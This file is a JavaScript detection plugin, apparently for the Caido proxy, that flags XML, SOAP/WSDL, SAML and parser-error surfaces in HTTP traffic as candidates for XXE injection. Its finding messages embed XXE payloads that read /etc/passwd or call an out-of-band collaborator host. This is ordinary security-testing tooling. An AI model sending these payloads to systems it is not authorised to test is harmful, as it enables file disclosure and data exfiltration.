/**
 * OpenHunt Detection: XXE / XML Processing Surface
 * ID: hunt-xxe-xml-processing-surface
 * Category: Injection
 * Colour: #f59e0b
 * Dedup: per-host-path
 * Skill refs: ~/.claude/skills/xxe-injection/
 * Community overlap: detect-viewstate covers __VIEWSTATE; we complement with broader XML/SOAP/SVG
 *   input surface, WSDL endpoints, SAML flows, and XML parser error patterns in responses.
 */
/**
 * Case-insensitive header lookup helper.
 * Caido SDK getHeaders() returns original-case keys (e.g. Content-Type, X-Powered-By).
 * This helper normalises them to lowercase for consistent access.
 */
function lowerHeaders(hdrs) {
  const out = {};
  const keys = Object.keys(hdrs);
  for (let i = 0; i < keys.length; i++) {
    out[keys[i].toLowerCase()] = hdrs[keys[i]];
  }
  return out;
}

export async function run({ request, response }, sdk) {
  if (!response) return;

  const host = request.getHost();
  const path = request.getPath();
  const method = request.getMethod();
  const query = request.getQuery() ?? '';
  const reqHeaders = lowerHeaders(request.getHeaders());
  const reqContentType = (reqHeaders['content-type']?.[0] ?? '').toLowerCase();
  const reqBody = request.getBody()?.toText() ?? '';
  const code = response.getCode();
  const respHeaders = lowerHeaders(response.getHeaders());
  const respContentType = (respHeaders['content-type']?.[0] ?? '').toLowerCase();
  const respBody = response.getBody()?.toText() ?? '';

  if ((response.getBody()?.length ?? 0) > 500000) return;

  const findings = [];

  // --- Detection A: XML content in request (input surface) ---
  const xmlContentTypes = [
    'application/xml',
    'text/xml',
    'application/soap+xml',
    'application/xhtml+xml',
    'image/svg+xml',
  ];
  const isXmlContentType = xmlContentTypes.some(ct => reqContentType.includes(ct));

  const xmlBodyPatterns = [
    /^<\?xml[\s>]/i,
    /<!DOCTYPE\s/i,
    /<!ENTITY\s/i,
    /<soap:/i,
    /<soapenv:/i,
  ];
  const hasXmlBody = xmlBodyPatterns.some(re => re.test(reqBody.trimStart()));

  // Multipart upload with XML-related filename
  const xmlUploadRe = /filename\s*=\s*["'][^"']*\.(xml|svg|xsl|xslt|dtd|wsdl)["']/i;
  const isXmlUpload = reqContentType.includes('multipart') && xmlUploadRe.test(reqBody);

  if (isXmlContentType || hasXmlBody || isXmlUpload) {
    let detail = 'Request sends XML-typed content';
    if (isXmlContentType) detail += `\nContent-Type: ${reqContentType}`;
    if (hasXmlBody) detail += '\nRequest body contains XML declaration, DOCTYPE, ENTITY, or SOAP envelope';
    if (isXmlUpload) detail += '\nMultipart upload includes XML-related file extension';
    detail += '\nTest for XXE via external entity injection:\n  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://burpcollaborator.net/">]>';

    findings.push({
      title: 'DETECT: XML Input Surface (XXE Candidate)',
      detail,
      confidence: isXmlContentType || hasXmlBody ? 'High' : 'Medium',
      slug: 'XmlInputSurface',
    });
  }

  // --- Detection B: SOAP / WSDL endpoint surface ---
  const fullPath = path + (query ? '?' + query : '');
  const soapWsdlPaths = [
    /[?&]wsdl(?:=|$)/i,
    /\/wsdl(?:\/|$)/i,
    /\/soap(?:\/|$)/i,
    /\/ws\//i,
    /\/services\//i,
    /\/xmlrpc(?:\.php)?(?:\/|$)/i,
  ];
  const isSoapWsdlPath = soapWsdlPaths.some(re => re.test(fullPath));

  if (isSoapWsdlPath) {
    findings.push({
      title: 'DETECT: SOAP / WSDL Endpoint Surface',
      detail: `Path matches SOAP/WSDL/XMLRPC endpoint pattern: ${path}\nEndpoints: WSDL services expose full operation surface for SOAP injection\nTest for XXE in SOAP body, WS-Security header injection, parameter tampering`,
      confidence: 'Medium',
      slug: 'SoapWsdlEndpoint',
    });
  }

  // SOAP response confirmation (upgrade confidence)
  const soapRespPatterns = [/<methodResponse>/i, /<fault>/i, /<soap:Fault>/i, /<faultstring>/i];
  if (soapRespPatterns.some(re => re.test(respBody))) {
    findings.push({
      title: 'DETECT: SOAP / XMLRPC Response Confirmed',
      detail: `Response contains SOAP/XMLRPC envelope elements (methodResponse, fault, soap:Fault, faultstring)\nPath: ${path}\nConfirmed XML processing — test XXE via SOAP body entity injection`,
      confidence: 'High',
      slug: 'SoapRespConfirmed',
    });
  }

  // --- Detection C: SAML surface ---
  const samlPathRe = /\/saml(?:\/|$)|\/sso(?:\/|$)/i;
  const samlBodyRe = /SAMLResponse|SAMLRequest|<samlp:|<saml:/i;
  const isSamlPath = samlPathRe.test(path);
  const isSamlBody = samlBodyRe.test(reqBody) || samlBodyRe.test(respBody);

  if (isSamlPath || isSamlBody) {
    const sources = [];
    if (isSamlPath) sources.push('SAML path pattern');
    if (isSamlBody) sources.push('SAMLResponse/SAMLRequest in body');
    findings.push({
      title: 'DETECT: SAML XML Processing Surface',
      detail: `SAML surface detected via: ${sources.join(', ')}\nSAML assertions are base64-encoded XML — decode and inject XXE entity into AuthnRequest or Response\nTest with <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]> before root element`,
      confidence: 'Medium',
      slug: 'SamlXmlSurface',
    });
  }

  // --- Detection D: XML parser errors in response ---
  const xmlParserErrors = [
    { re: /SAXParseException|XMLReader|XMLParser|DOMParser|SimpleXML/i, name: 'XML parser class name' },
    { re: /DOCTYPE is disallowed when the feature/i, name: 'DOCTYPE feature disabled message' },
    { re: /FEATURE_SECURE_PROCESSING/i, name: 'FEATURE_SECURE_PROCESSING reference' },
    { re: /entity\s+(?:reference\s+)?not allowed/i, name: 'entity not allowed error' },
    { re: /XML\s+parser\s+error/i, name: 'generic XML parser error' },
    { re: /Failed to parse XML/i, name: 'Failed to parse XML' },
    { re: /com\.sun\.xml\.|org\.xml\.sax\.|javax\.xml\./i, name: 'Java XML parser stack trace' },
    { re: /<?xml[^>]*?>\s*<!DOCTYPE[^>]*?SYSTEM/i, name: 'DOCTYPE SYSTEM reflected in error' },
    { re: /Premature end of file|Content is not allowed in prolog/i, name: 'XML structure error' },
  ];

  for (const { re, name } of xmlParserErrors) {
    if (re.test(respBody)) {
      findings.push({
        title: `DETECT: XML Parser Error in Response (${name})`,
        detail: `Response reveals XML parser internals: ${name}\nThis confirms server-side XML parsing — blind XXE may succeed even without error-based extraction\nTest with OOB exfiltration: <!ENTITY xxe SYSTEM "http://collaborator/">`,
        confidence: 'High',
        slug: 'XmlParserError',
      });
      break; // One parser-error finding per response
    }
  }

  // --- Create findings ---
  for (const f of findings) {
    const dedupeKey = `detect:hunt-xxe-xml-surface:${host}:${path}:${f.slug}`;

    await sdk.findings.create({
      title: f.title,
      description: `Host: ${host}\nPath: ${path}\nMethod: ${method}\nConfidence: ${f.confidence}\n${f.detail}\nSkill: ~/.claude/skills/xxe-injection/`,
      reporter: 'openhunt-detect',
      request,
      dedupeKey: dedupeKey,
    });
  }
}
